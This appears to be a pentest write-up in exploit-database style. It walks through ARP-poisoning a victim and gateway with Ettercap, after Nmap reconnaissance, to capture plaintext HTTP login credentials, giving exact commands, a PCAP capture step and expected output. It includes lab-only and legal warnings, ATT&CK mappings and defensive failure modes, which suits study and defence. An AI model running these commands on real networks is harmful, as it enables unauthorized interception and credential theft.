# HTTP Credential Sniffing via Ettercap ARP Poisoning with Nmap Reconnaissance

**Affected Application:** Any HTTP-Only web application All HTTP-only services
**Severity:** High
**Author:** @AdminGhost
**License:** Educational Use Only

**Platforms:** Linux, Network/Layer 2
**Vulnerability Types:** Cleartext Transmission (CWE-319), Insufficiently Protected Credentials (CWE-522), Missing Encryption (CWE-311), ARP Spoofing
**Attack Vector:** Adjacent Network (Layer 2 LAN access) — ARP cache poisoning leading to passive HTTP traffic intercep
**Outcomes:** Credential Theft, Data Exposure, Session Hijacking

---

## Executive Summary
An attacker on the same Layer 2 broadcast domain as a victim uses Nmap to enumerate live hosts and HTTP services, then uses Ettercap to perform ARP cache poisoning, inserting itself as a transparent relay between the victim and the default gateway. When the victim submits credentials to an HTTP login page, Ettercap passively captures the plaintext POST request, exposing the username and password in full.

## Technical Description
Root cause: HTTP transmits all data, credentials included, in unencrypted plaintext, and ARP has no authentication mechanism — any host can broadcast a gratuitous ARP reply claiming to be any IP, and most OSes blindly accept and cache it. Combined, these let any attacker with local network access trivially intercept credentials. ARP poisoning has been documented since the late 1990s and Ettercap has been maintained since 2001; HTTP credential interception was a primary motivator for the industry-wide push to HTTPS (Google's HTTPS Everywhere, 2014; Let's Encrypt, 2015), yet HTTP-only services remain common in internal corporate apps, legacy software, and network/IoT management interfaces. This is a foundational technique in the credential access and lateral movement phases: after initial access via VPN compromise, phishing or physical access, it lets an attacker rapidly harvest further credentials (HR portals, legacy ERP, device admin panels, CI/CD dashboards) that often carry domain-wide validity, enabling rapid privilege escalation. Violates PCI-DSS Requirements 4.2 and 8, GDPR Article 32, and HIPAA §164.312(e)(2)(ii). Mapped to MITRE ATT&CK T1557 (Adversary-in-the-Middle), T1040 (Network Sniffing) and T1557.002 (ARP Cache Poisoning). Modern variants add SSLStrip/SSLStrip+ with DNS spoofing to downgrade HTTPS and bypass non-preloaded HSTS; Bettercap has largely superseded Ettercap for active engagements.

## Prerequisites
- Attacker on the same Layer 2 broadcast domain as the victim (same LAN, VLAN, or WiFi network)
- IP forwarding enabled on the attacker machine to transparently relay traffic and avoid detection via connectivity disruption
- Victim authenticates to an HTTP (non-TLS) endpoint while the MITM session is active
- Kali Linux (or equivalent) with Ettercap and Nmap installed; root/sudo for raw socket operations and ARP injection

## Test Environment
```
Kali Linux VM (bridged or host-only adapter to share the broadcast domain with the target) plus a second VM/device running an HTTP web application with a login form (e.g. DVWA or a legacy internal service in a lab), both on the same LAN subnet. Tools: nmap, ettercap (ettercap-graphical or ettercap-text-only), root privileges, IP forwarding enabled via kernel parameter. Must only be performed in an isolated lab or with explicit written authorization — ARP poisoning on a production network can cause connectivity disruption and constitutes unauthorized interception under the CFAA and equivalent statutes.
```

## Environment Setup
1) Identify the local subnet/interface: `ip a`.
2) Discover live hosts: `nmap -sn 192.168.1.0/24`.
3) Identify HTTP services: `nmap -sV -p 80,8080,8000,443 192.168.1.0/24` and note the victim and gateway IPs.
4) Enable IP forwarding: `echo 1 > /proc/sys/net/ipv4/ip_forward` (verify with `cat /proc/sys/net/ipv4/ip_forward`).

## Step-by-Step Reproduction

### Step 01: ARP-poison the victim and gateway
**Action:**
`ettercap -T -q -i eth0 -M arp:remote /192.168.1.100// /192.168.1.1//` (victim then gateway), or via GUI: Sniff -> Unified sniffing -> Hosts -> Scan for hosts -> Target 1 = victim, Target 2 = gateway -> Mitm -> ARP poisoning -> Remote -> Start sniffing.

**Expected Outcome:**
Victim's ARP cache maps the gateway IP to the attacker's MAC (`arp -a` on the victim)

### Step 02: Capture credentials
**Action:**
Wait for the victim to submit credentials on an HTTP login page. Ettercap's http dissector extracts common credential field names from the POST body automatically.

**Expected Outcome:**
Ettercap terminal shows `USER:` and `PASS:` fields in plaintext for the captured HTTP POST

### Step 03: Optional: log to PCAP
**Action:**
`ettercap -T -q -i eth0 -M arp:remote /192.168.1.100// /192.168.1.1// -w capture.pcap`, then open in Wireshark with filter `http.request.method == "POST"`

**Expected Outcome:**
Wireshark shows the full HTTP POST body with credentials in application/x-www-form-urlencoded form

## Success Indicator
Ettercap terminal output (or Wireshark on the saved PCAP) shows the captured USER/PASS fields in cleartext corresponding to the credentials the victim entered; the victim experiences no connectivity disruption.

## Known Failure Modes
Fails if the target enforces HTTPS (TLS 1.2+) or HSTS; if the network uses Dynamic ARP Inspection (DAI) or static ARP entries; if the attacker is not on the same broadcast domain; if IP forwarding is not enabled (victim loses connectivity, triggering awareness); or if the browser auto-upgrades to HTTPS.

## References & Citations
- **[TOOL]** Ettercap Project (https://www.ettercap-project.org/)
- **[DOCS]** Nmap Reference Guide (https://nmap.org/book/man.html)
- **[DOCS]** MITRE ATT&CK T1557.002 — ARP Cache Poisoning (https://attack.mitre.org/techniques/T1557/002/)
- **[TOOL]** Bettercap (modern successor to Ettercap) (https://www.bettercap.org/)

